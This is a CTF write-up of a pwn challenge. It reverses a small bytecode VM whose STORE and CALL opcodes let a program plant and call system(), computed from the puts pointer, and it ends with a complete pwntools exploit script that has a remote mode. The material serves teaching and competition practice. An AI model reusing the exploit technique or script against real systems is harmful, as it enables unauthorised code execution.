---
title: mini vm
date: 2026-11-30
category: pwn
event: N0v4CTF 2026
standfirst: >-
  A stripped, hand-written bytecode VM. Reversing the dispatch table shows LOAD/STORE index a global array that includes the dlsym'd puts pointer, which yields system = puts + (system_off - puts_off) and a one-argument indirect call.
summary: N0v4CTF 2026 · bytecode VM, LOAD/STORE over the GOT, indirect call to system
solver: w6rst
points: 500
files:
  - mini_vm
  - libc.so.6
  - ld-linux-x86-64.so.2
checksec:
  relro: Partial
  canary: true
  nx: true
  pie: false
  rpath: none
  runpath: $ORIGIN
  fortify: false
---

## Challenge Analysis

The binary is a small non-PIE ELF. `main` prints a banner, then:

```asm
4017e9  mov edx, 0x1000
4017f5  lea rsi, 0x404324
4017fd  call read(0, 0x404324, 0x1000)     ; program bytes
401818  mov [0x405324], eax                ; program length
4018a5  call run()
```

Relevant globals:

```text
0x404080  VM stack base (qword array)
0x404320  sp
0x404324  program buffer
0x405324  program length
0x405328  pc
0x404100  dlsym("puts")
0x404108  dlsym("printf")
0x404110  dlsym("exit")
0x404118  0
```

`init()` populates the three function pointers with `dlsym(RTLD_DEFAULT, name)`.

`run()` dispatches on one byte through a jump table at `0x402084` (13 entries):

| op | meaning | op | meaning |
|----|---------|----|---------|
| 0 | NOP | 6 | STORE idx, val |
| 1 | PUSH64 imm | 7 | LOAD idx |
| 2 | DROP | 8 | CALL idx |
| 3 | ADD | 9 | JMP rel16 |
| 4 | SUB | 10 | JZ rel16 |
| 5 | PRINT `%ld` | 11 | DUP |
| 12 | HALT | | |

Two different addressing schemes overlap, which is the whole trick:

- `push`/`pop` use the window starting at index 20 (`0x404080 + (sp+0x14)*8`).
- `LOAD`/`STORE idx` index the global array **directly** (`0x404080 + idx*8`), idx is a byte, so `0..255`.
- `CALL idx` reads `*(0x404080 + (idx+0x10)*8)` and calls it with the popped argument as `rdi`.

So `CALL 0/1/2` invoke `puts`/`printf`/`exit`, and `STORE` can overwrite any of those slots earlier.

## Vulnerability

The VM exposes an arbitrary indirect call with one controlled argument, plus arithmetic on 64-bit values. There is no check that a stored value is a legitimate VM-handle, so any value can be planted in a slot and called.

That is enough to compute a libc address at runtime without a leak: the `puts` pointer is already available to the program, and `system - puts` is a constant for a given libc. Since the service ships its own `libc.so.6` (the ELF interpreter is `./ld-linux-x86-64.so.2`), the delta from the handout's libc matches the remote.

A pitfall found during development: `LOAD 0` is `stack[0]`, which is zero, not `puts`. `puts` is `LOAD 16`; the initial attempt loaded 0, added the delta, and crashed with `RIP ≈ -0x2e0e0` — a useful confirmation that `ADD` ran but the base was wrong.

## Exploitation

Bytecode:

```text
LOAD 16                 ; puts@libc
PUSH64 (system - puts)  ; constant delta
ADD                     ; system@libc
STORE 40                ; stash it outside the push window
PUSH64 0x404324+64      ; pointer to "cat /flag.txt" inside the program buffer
CALL 24                 ; stack[24+16] = stack[40] -> system(str)
HALT
```

The command string sits at a known offset in the program buffer (non-PIE, `0x404324`), and the code halts before the PC reaches it.

Final detail: the service keeps the flag at `/flag.txt`, not in the working directory — `ls -la /` showed `flag.txt` at the root, which is why `cat flag.txt` alone printed nothing during enumeration.

Run `python3 exploit.py <host> <port> REMOTE` (add `GDB` for a debugger session):

```python title="exploit.py"
import sys
from pwn import *

def start(argv=[], *a, **kw):
    if args.GDB:
        return gdb.debug([exe] + argv, gdbscript=gdbscript, *a, **kw)
    elif args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]), *a, **kw)
    else:
        return process([exe] + argv, *a, **kw)

gdbscript = '''
init-pwndbg
set follow-fork-mode parent
set follow-exec-mode same
continue
'''.format(**locals())

exe = './x/handout/mini_vm'
elf = context.binary = ELF(exe, checksec=False)
libc = ELF('./x/handout/libc.so.6', checksec=False)
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'info'   # 'debug' for packet tracing

def logleak(name, val):  log.success(name+' = %#x' % val)
def loglibc(): log.success('libc addr = %#x' % libc.address)
def logpie(): log.success('pie addr = %#x' % elf.address)
def sa(delim,data): return io.sendafter(delim,data)
def sla(delim,line): return io.sendlineafter(delim,line)
def sl(line): return io.sendline(line)


# ===========================================================
#                    EXPLOIT GOES HERE
# ===========================================================

# opcodes: 1=PUSH64, 3=ADD, 6=STORE idx, 7=LOAD idx, 8=CALL idx, 12=HALT
# CALL idx -> stack[idx+0x10]; slot 16 = dlsym("puts")
PROG = 0x404324          # bytecode buffer, non-PIE
STROFF = 64
STR_ADDR = PROG + STROFF
DELTA = (libc.sym['system'] - libc.sym['puts']) & 0xFFFFFFFFFFFFFFFF
CMD = b'cat /flag.txt'

program = flat(
    bytes([7, 16]),              # LOAD 16  -> puts@libc
    bytes([1]), DELTA,           # PUSH64 delta
    bytes([3]),                  # ADD      -> system@libc
    bytes([6, 40]),              # STORE 40
    bytes([1]), STR_ADDR,        # PUSH64 str
    bytes([8, 24]),              # CALL 24 (stack[40])
    bytes([12]),                 # HALT
)
program = program.ljust(STROFF, b'\x00') + CMD + b'\x00'

io = start()
sa(b'bytecode', program)

io.interactive()
```
